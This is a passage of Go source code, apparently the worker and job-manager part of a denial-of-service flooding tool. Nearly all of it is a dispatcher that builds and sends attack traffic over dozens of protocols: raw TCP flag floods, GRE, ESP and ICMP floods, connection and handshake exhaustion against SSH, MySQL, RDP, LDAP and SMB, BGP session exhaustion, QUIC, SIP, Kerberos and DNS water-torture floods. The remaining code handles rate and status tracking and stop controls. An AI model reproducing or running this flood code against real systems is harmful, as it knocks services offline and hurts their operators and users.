		binary.BigEndian.PutUint32(pseudo[32:36], uint32(len(p)))
		pseudo[39] = 58
		cs := checksum(append(pseudo, p...))
		binary.BigEndian.PutUint16(p[2:4], cs)
		if _, err := pc.WriteTo(p, &net.IPAddr{IP: dst}); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(len(p)))
	case m == "gre_flood" || m == "esp_flood":
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		proto := "gre"
		if m == "esp_flood" {
			proto = "esp"
		}
		pc, err := net.ListenPacket("ip4:"+proto, "0.0.0.0")
		if err != nil {
			fail()
			return
		}
		defer pc.Close()
		sz := optInt(j, map[bool]string{true: "gre", false: "esp"}[m == "gre_flood"], "payload_size", 64)
		if sz < 4 {
			sz = 4
		}
		if sz > 1400 {
			sz = 1400
		}
		p := make([]byte, sz)
		if m == "gre_flood" {
			p[0] = 0
			p[1] = 0
			binary.BigEndian.PutUint16(p[2:4], 0x0800)
		} else {
			_, _ = rand.Read(p)
		}
		if _, err := pc.WriteTo(p, &net.IPAddr{IP: net.ParseIP(host)}); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(len(p)))
	case m == "tcp_syn_flood" || m == "tcp_ack_flood" || m == "tcp_rst_flood" || m == "tcp_fin_flood" || m == "tcp_null_flood" || m == "tcp_xmas_flood":
		flags := map[string]byte{"tcp_syn_flood": 0x02, "tcp_ack_flood": 0x10, "tcp_rst_flood": 0x04, "tcp_fin_flood": 0x01, "tcp_null_flood": 0x00, "tcp_xmas_flood": 0x29}[m]
		if err := sendRawTCP(ctx, j.req.Target, flags, optInt(j, "tcp", "payload_size", 0)); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(20 + int64(optInt(j, "tcp", "payload_size", 0)))
	case m == "tcp_connect":
		c, err := (&net.Dialer{Timeout: 2 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		c.Close()
		j.connsOpened.Add(1)
		okData(0)
	case m == "ike_isakmp_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		p := make([]byte, 28)
		_, _ = rand.Read(p[8:24])
		p[16] = 1
		p[18] = 2
		p[19] = byte(optInt(j, "protocol", "exchange_type", 2))
		binary.BigEndian.PutUint32(p[24:28], 28)
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "bgp_session_exhaust":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		asn := optInt(j, "protocol", "asn", 65000)
		p := make([]byte, 29)
		for i := range p {
			p[i] = 0xff
		}
		p[16] = 19
		p[18] = 4
		binary.BigEndian.PutUint16(p[20:22], 4)
		binary.BigEndian.PutUint16(p[22:24], uint16(asn))
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.connsOpened.Add(1)
		j.connsActive.Add(1)
		defer j.connsActive.Add(-1)
		holdConn(ctx, c, optInt(j, "protocol", "hold_seconds", 10))
		okData(int64(n))
	case m == "diameter_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		cmd := optInt(j, "protocol", "command_code", 257)
		p := make([]byte, 20)
		p[0] = 1
		binary.BigEndian.PutUint32(p[4:8], uint32(time.Now().UnixNano()))
		binary.BigEndian.PutUint32(p[12:16], uint32(cmd))
		p[19] = 0
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "kerberos_asreq_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		p := make([]byte, 32)
		_, _ = rand.Read(p)
		p[0] = 0x6a
		binary.BigEndian.PutUint16(p[1:3], uint16(len(p)))
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "amqp_open_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		if _, err := c.Write([]byte{'A', 'M', 'Q', 'P', 0, 0, 9, 1}); err != nil {
			fail()
			return
		}
		j.connsOpened.Add(1)
		j.connsActive.Add(1)
		defer j.connsActive.Add(-1)
		holdConn(ctx, c, optInt(j, "protocol", "hold_seconds", 20))
		okData(8)
	case m == "tcp_connection_exhaust" || m == "tcp_zero_window" || m == "database_connection_exhaust" || m == "auth_handshake_exhaust" || m == "mongodb_handshake_flood" || m == "slow_tcp_connect" || m == "smtp_handshake_flood" || m == "ssh_handshake_flood" || m == "ftp_handshake_flood" || m == "redis_handshake_flood" || m == "mysql_handshake_flood" || m == "mqtt_connect_flood" || m == "smb_negotiate_flood" || m == "ldap_bind_flood" || m == "rdp_handshake_flood":
		c, err := (&net.Dialer{Timeout: 2 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		j.connsOpened.Add(1)
		j.connsActive.Add(1)
		defer j.connsActive.Add(-1)
		banner := map[string]string{"smtp_handshake_flood": "EHLO flood.test\r\n", "redis_handshake_flood": "*1\r\n$4\r\nPING\r\n", "mqtt_connect_flood": "", "ldap_bind_flood": ""}[m]
		if b := optStr(j, "protocol", "banner", banner); b != "" {
			_, _ = c.Write([]byte(b))
			j.framesSent.Add(1)
		}
		hold := optInt(j, "tcp", "hold_seconds", optInt(j, "protocol", "hold_seconds", optInt(j, "slow", "hold_seconds", 5)))
		if m == "slow_tcp_connect" {
			_, _ = c.Write([]byte("x"))
			time.Sleep(time.Duration(optInt(j, "slow", "send_interval_ms", 800)) * time.Millisecond)
		}
		holdConn(ctx, c, hold)
		okData(0)
	case m == "http3_initial_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		dcid := make([]byte, 8)
		scid := make([]byte, 8)
		_, _ = rand.Read(dcid)
		_, _ = rand.Read(scid)
		p := []byte{0xc3, 0, 0, 0, 1, byte(len(dcid))}
		p = append(p, dcid...)
		p = append(p, byte(len(scid)))
		p = append(p, scid...)
		p = append(p, 0, 0x44, 0xb0) // token len 0, length varint 1200
		sz := optInt(j, "quic", "packet_size", 1200)
		if sz < 64 {
			sz = 64
		}
		if sz > 1452 {
			sz = 1452
		}
		randPayload := make([]byte, sz)
		_, _ = rand.Read(randPayload)
		p = append(p, randPayload...)
		n, err := c.Write(p)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "quic_version_negotiation_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		var pkt []byte
		dcid := make([]byte, 8)
		scid := make([]byte, 8)
		_, _ = rand.Read(dcid)
		_, _ = rand.Read(scid)
		pkt = append(pkt, 0x80, 0, 0, 0, 0, byte(len(dcid)))
		pkt = append(pkt, dcid...)
		pkt = append(pkt, byte(len(scid)))
		pkt = append(pkt, scid...)
		pkt = append(pkt, 0, 0, 0, 1, 0x6b, 0x33, 0x43, 0xcf) // supported version 1 + draft-29
		n, err := c.Write(pkt)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "icmp_flood" || m == "icmp_big_packet" || m == "icmp_type3_flood" || m == "icmp_frag_needed_flood" || m == "icmp_time_exceeded_flood":
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		c, err := (&net.Dialer{Timeout: 2 * time.Second}).DialContext(ctx, "ip4:icmp", host)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		sz := optInt(j, "udp", "payload_size", 32)
		if m == "icmp_big_packet" {
			sz = optInt(j, "udp", "payload_size", 1400)
		}
		if sz < 8 {
			sz = 8
		}
		if sz > 1400 {
			sz = 1400
		}
		p := make([]byte, sz)
		p[0] = 8
		p[1] = 0
		if m == "icmp_type3_flood" || m == "icmp_frag_needed_flood" {
			p[0] = 3
			p[1] = 3
			if m == "icmp_frag_needed_flood" {
				p[1] = 4
			}
		} else if m == "icmp_time_exceeded_flood" {
			p[0] = 11
			p[1] = 0
		}
		binary.BigEndian.PutUint16(p[4:6], uint16(time.Now().UnixNano()))
		if m != "ipv6_nd_flood" {
			copy(p[8:], []byte("RainCough"))
		}
		cs := checksum(p)
		binary.BigEndian.PutUint16(p[2:4], cs)
		if _, err := c.Write(p); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(len(p)))
	case m == "sip_options_flood" || m == "sip_invite_flood" || m == "radius_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(2 * time.Second))
		var payload []byte
		if m == "sip_options_flood" || m == "sip_invite_flood" {
			verb := "OPTIONS"
			if m == "sip_invite_flood" {
				verb = "INVITE"
			}
			payload = []byte(verb + " sip:" + j.req.Target + " SIP/2.0\r\nVia: SIP/2.0/UDP 127.0.0.1:5060;branch=z9hG4bK\r\nMax-Forwards: 70\r\nCall-ID: flood@local\r\nCSeq: 1 " + verb + "\r\nContent-Length: 0\r\n\r\n")
		} else {
			payload = make([]byte, 32)
			payload[0] = 1
			payload[1] = byte(int(time.Now().UnixNano()) & 0xff)
			binary.BigEndian.PutUint16(payload[2:4], 32)
			u := optStr(j, "protocol", "username", "flood")
			if len(u) > 20 {
				u = u[:20]
			}
			copy(payload[20:], []byte{1, byte(2 + len(u))})
			copy(payload[22:], u)
		}
		n, err := c.Write(payload)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case m == "rtsp_describe_flood":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "tcp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		u := optStr(j, "protocol", "url", "rtsp://"+j.req.Target+"/")
		n, err := c.Write([]byte("DESCRIBE " + u + " RTSP/1.0\r\nCSeq: 1\r\nUser-Agent: flood\r\n\r\n"))
		if err != nil {
			fail()
			return
		}
		okData(int64(n))
	case m == "udp_flood" || m == "udp_big_packet" || m == "udp_raw" || m == "udp_keepalive_exhaust":
		c, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer c.Close()
		_ = c.SetDeadline(time.Now().Add(2 * time.Second))
		if m == "udp_big_packet" {
			body = []byte(strings.Repeat("x", min(1472, max(1, optInt(j, "udp", "payload_size", 1400)))))
		}
		if len(body) == 0 {
			body = []byte(strings.Repeat("x", 64))
		}
		n, err := c.Write(body)
		if err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(n))
	case strings.HasPrefix(m, "dns_"):
		host, _, err := net.SplitHostPort(j.req.Target)
		if err != nil {
			fail()
			return
		}
		dc, err := (&net.Dialer{Timeout: 3 * time.Second}).DialContext(ctx, "udp", j.req.Target)
		if err != nil {
			fail()
			return
		}
		defer dc.Close()
		q := optStr(j, "dns", "qname", optStr(j, "dns", "base_domain", "example.com"))
		if strings.HasPrefix(m, "dns_nxdomain") || strings.HasPrefix(m, "dns_random") {
			var rb [4]byte
			_, _ = rand.Read(rb[:])
			q = hex.EncodeToString(rb[:]) + "." + q
		}
		if m == "dns_water_torture" {
			labels := optInt(j, "dns", "labels", 3)
			if labels < 1 {
				labels = 1
			}
			if labels > 16 {
				labels = 16
			}
			prefix := []string{}
			for k := 0; k < labels; k++ {
				var rb [4]byte
				_, _ = rand.Read(rb[:])
				prefix = append(prefix, hex.EncodeToString(rb[:]))
			}
			q = strings.Join(prefix, ".") + "." + q
		}
		_ = host
		pkt := buildDNSQuery(q, strings.ToUpper(optStr(j, "dns", "qtype", "A")))
		if _, err := dc.Write(pkt); err != nil {
			fail()
			return
		}
		j.packets.Add(1)
		okData(int64(len(pkt)))
	default:
		fail()
	}
}

func checksum(b []byte) uint16 {
	var sum uint32
	for i := 0; i+1 < len(b); i += 2 {
		sum += uint32(binary.BigEndian.Uint16(b[i : i+2]))
	}
	if len(b)%2 == 1 {
		sum += uint32(b[len(b)-1]) << 8
	}
	for (sum >> 16) != 0 {
		sum = (sum & 0xffff) + (sum >> 16)
	}
	return ^uint16(sum)
}

func buildDNSQuery(qname, qtype string) []byte {
	return buildDNSQueryFlags(qname, qtype, 0x0100, 1)
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}
func max(a, b int) int {
	if a > b {
		return a
	}
	return b
}

// runtimeGosched is separated to keep the worker loop easy to test.
func runtimeGosched() { time.Sleep(time.Microsecond) }

func (m *Manager) status(j *job) JobStatus {
	if j == nil {
		return JobStatus{}
	}
	state, _ := j.state.Load().(string)
	reason, _ := j.stopReason.Load().(string)
	errText, _ := j.errText.Load().(string)
	elapsed := time.Since(j.started).Seconds()
	remaining := time.Until(j.ends).Seconds()
	if state == "completed" || state == "stopped" || state == "failed" {
		if end := j.endedAt.Load(); end > 0 {
			elapsed = time.Unix(0, end).Sub(j.started).Seconds()
		}
		remaining = 0
	}
	if elapsed < 0 {
		elapsed = 0
	}
	if remaining < 0 {
		remaining = 0
	}
	pps := 0.0
	if elapsed > 0 {
		pps = float64(j.sent.Load()) / elapsed
	}
	st := JobStatus{JobID: j.id, State: state, Target: j.req.Target, Method: j.req.Method, StartedAt: j.started.Unix(), EndsAt: j.ends.Unix(), ElapsedSec: elapsed, RemainingSec: remaining, Concurrency: j.req.Concurrency, RatePPS: j.req.RatePPS, RequestsSent: j.sent.Load(), RequestsOK: j.ok.Load(), RequestsErr: j.errs.Load(), BytesSent: j.bytes.Load(), CurrentPPS: pps, ActiveWorkers: int(j.active.Load()), StopReason: reason, Error: errText,
		PacketsSent: j.packets.Load(), ConnectionsOpened: j.connsOpened.Load(), ConnectionsActive: int(j.connsActive.Load()), StreamsOpened: j.streams.Load(), FramesSent: j.framesSent.Load(), HandshakesStarted: j.hsStarted.Load(), HandshakesOK: j.hsOK.Load(), HandshakesFailed: j.hsFailed.Load(), Timeouts: j.timeouts.Load(), Dropped: j.dropped.Load()}
	if sp, ok := LookupSpec(j.req.Method); ok {
		st.Category, st.Unit = sp.Category, sp.Unit
	}
	return st
}

func (m *Manager) Status(jobID string) (JobStatus, bool) {
	m.mu.Lock()
	defer m.mu.Unlock()
	j := m.jobs[jobID]
	if j == nil {
		return JobStatus{}, false
	}
	return m.status(j), true
}

func (m *Manager) List() []JobStatus {
	m.mu.Lock()
	defer m.mu.Unlock()
	out := make([]JobStatus, 0, len(m.jobs))
	for _, j := range m.jobs {
		out = append(out, m.status(j))
	}
	return out
}

func (m *Manager) Stop(jobID string) (JobStatus, error) {
	m.mu.Lock()
	j := m.jobs[jobID]
	m.mu.Unlock()
	if j == nil {
		return JobStatus{}, ErrNotFound
	}
	j.stopReason.Store("user_stop")
	if st, _ := j.state.Load().(string); st == "running" || st == "queued" {
		j.state.Store("stopping")
	}
	j.cancel()
	return m.status(j), nil
}

func (m *Manager) StopAll() {
	m.mu.Lock()
	for _, j := range m.jobs {
		j.cancel()
	}
	m.mu.Unlock()
}
